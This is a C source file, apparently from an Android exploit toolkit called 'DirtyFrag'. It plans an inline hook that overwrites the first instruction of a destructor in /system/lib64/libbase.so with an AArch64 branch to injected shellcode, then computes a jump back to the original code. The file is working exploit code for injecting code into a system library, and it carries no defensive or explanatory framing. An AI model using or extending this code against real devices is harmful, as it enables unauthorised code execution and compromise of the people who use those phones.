// SPDX-License-Identifier: GPL-2.0-only
#include "hook_planner.h"

#include "elf64_aarch64.h"

#include <stdio.h>
#include <string.h>

int dirtyfrag_plan_hook(const char *lib, const char *sym, size_t stage_len,
                        struct dirtyfrag_hook_plan *plan) {
    const uint32_t BRANCH = 0x14000000;
    if (!lib || !sym || !plan) return -1;
    if (stage_len < 16 || stage_len > DIRTYFRAG_MAX_SHELLCODE_SIZE) {
        printf("unexpected blob len %u\n", (unsigned int)stage_len);
        return -1;
    }
    size_t padded = ((size_t)stage_len + 15u) & ~(size_t)15u;
    if (padded > DIRTYFRAG_MAX_PATCH_LEN) return -1;

    memset(plan, 0, sizeof(*plan));
    plan->lib = lib;
    plan->sym = sym;
    plan->stage_len = stage_len;
    plan->padded = padded;

    printf("Finding symbol offsets for %s:\n", lib);
    int fr = find_hook_target(lib, sym, &plan->hook_off, &plan->shell_off,
                              &plan->first_insn, padded);
    if (fr) {
        printf("find_hook_target failed (%d) for %s\n", fr, lib);
        return fr;
    }
    /* A previous DirtyFrag run already replaced the first instruction at the
     * hook site with a branch. Restore the known original first instruction of
     * libbase _ZN7android4base10LogMessageD1Ev (sub sp, sp, #0x70) so the new
     * shellcode executes it before returning to hook+4. */
    if (strcmp(lib, "/system/lib64/libbase.so") == 0 &&
        strcmp(sym, "_ZN7android4base10LogMessageD1Ev") == 0) {
        plan->first_insn = 0xd101c3ffu;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%zu\n",
           (unsigned long)plan->hook_off, (unsigned long)plan->shell_off, padded);

    plan->hook_insn =
            BRANCH | (uint32_t)((((int64_t)plan->shell_off + DIRTYFRAG_BLOB_CODE_OFF -
                                  (int64_t)plan->hook_off) >> 2) & 0x3ffffff);
    if (plan->first_insn == plan->hook_insn) {
        printf("%s hook site already branches to our shellcode; refusing\n", lib);
        return -1;
    }
    plan->jmpback =
            BRANCH | (uint32_t)(((((int64_t)plan->hook_off + 4) -
                                  ((int64_t)plan->shell_off + stage_len - 4)) >> 2) &
                                0x3ffffff);
    plan->tramp_aligned = plan->hook_off & ~(uint64_t)15;
    plan->tramp_pos = (uint32_t)(plan->hook_off & 15);
    if (plan->tramp_pos + 4 > 16) return -1;
    return 0;
}
